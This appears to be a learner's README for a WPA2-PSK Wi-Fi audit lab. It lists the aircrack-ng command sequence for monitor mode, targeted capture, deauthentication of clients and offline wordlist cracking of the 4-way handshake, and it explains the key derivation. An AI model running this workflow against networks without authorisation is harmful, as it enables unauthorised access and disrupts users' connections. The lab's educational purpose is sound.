🛡️ Wireless Security Audit Lab (WPA2-PSK)

📌 Overview

This project documents my learning journey in wireless security auditing under a controlled and authorized lab environment.

The primary goal is not simply “cracking Wi-Fi”, but understanding:

- how WPA2 authentication works
- how wireless packets are exchanged
- how handshake-based verification operates
- how Linux wireless interfaces interact with low-level networking tools

The project focuses on protocol understanding, packet capture, troubleshooting, and workflow reconstruction.

---

🛠️ Tech Stack

Category| Details
OS| Kali Linux
Shell| Bash
Wireless Suite| Aircrack-ng
Tools| airmon-ng / airodump-ng / aireplay-ng / aircrack-ng
Packet Analysis| Wireshark
Wireless Adapter| RTL8812AU

---

📖 Audit Workflow

1️⃣ Environment Preparation (Monitor Mode)

Switch the wireless adapter from managed mode to monitor mode.

sudo airmon-ng check kill
sudo airmon-ng start wlan0

Goal

Enable passive packet capture and raw wireless frame monitoring.

---

2️⃣ Target Discovery & Packet Capture

Lock onto a target BSSID and channel while exporting captured packets.

sudo airodump-ng -c [CHANNEL] --bssid [BSSID] \
-w ~/Desktop/audit_output wlan0

Goal

Capture:

- Beacon Frames
- Probe Requests
- EAPOL Handshake Frames

---

3️⃣ Deauthentication Trigger

Force a client reconnection in order to capture the WPA2 4-way handshake.

sudo aireplay-ng -0 5 -a [BSSID] wlan0

Goal

Trigger reauthentication traffic between AP and client.

---

4️⃣ Offline Key Verification

Verify candidate passwords against the captured WPA2 handshake.

aircrack-ng -w wordlist.txt ~/Desktop/*.cap

Goal

Understand how WPA2 allows offline password validation once the handshake is captured.

---

🔐 WPA2 Handshake Logic

The most important learning outcome was understanding the relationship between:

- PMK (Pairwise Master Key)
- PTK (Pairwise Transient Key)
- MIC (Message Integrity Code)

The WPA2 4-way handshake does NOT directly transmit the Wi-Fi password.

Instead:

1. Both sides derive cryptographic material independently
2. Nonces are exchanged
3. Keys are generated dynamically
4. MIC values are validated

Core relationship:

PMK + ANonce + SNonce + MAC(AP) + MAC(Client) → PTK

This explains why captured handshakes can later be verified offline without reconnecting to the AP.

---

🧠 Troubleshooting & Insights

🔹 Channel Hopping Issues

Encountered unstable channel locking caused by:

- monitor mode conflicts
- background processes
- Realtek driver behavior

Solved through:

sudo pkill airodump-ng
sudo iw dev wlan0 set channel 1

---

🔹 Permission & File Ownership

Captured ".cap" files generated under root privileges required manual cleanup:

sudo rm -f *.cap

This helped reinforce Linux permission management concepts.

---

🔹 Bash Muscle Memory Training

Disabled shell autosuggestions and practiced blind command execution in Bash.

Purpose:

- reduce dependency on shell hints
- improve command recall speed
- strengthen workflow memorization

---

🔹 Packet Awareness

Learned to inspect:

- file timestamps
- capture sizes
- handshake indicators
- EAPOL packet presence

instead of blindly trusting tool output.

---

⚖️ Legal & Ethical Disclaimer

This project is conducted strictly within authorized lab environments and personal test networks.

The purpose is:

- education
- protocol analysis
- defensive security learning

Unauthorized access to external networks is illegal and unethical.

---

✍️ Summary

The biggest gain from this lab was not obtaining a password.

It was understanding how wireless authentication actually works beneath the surface:

- radio signals
- packet exchange
- authentication logic
- offline verification mechanisms

Future learning directions include:

- deeper protocol analysis
- packet inspection
- Linux networking internals
- wireless security research
- operating system level networking behavior
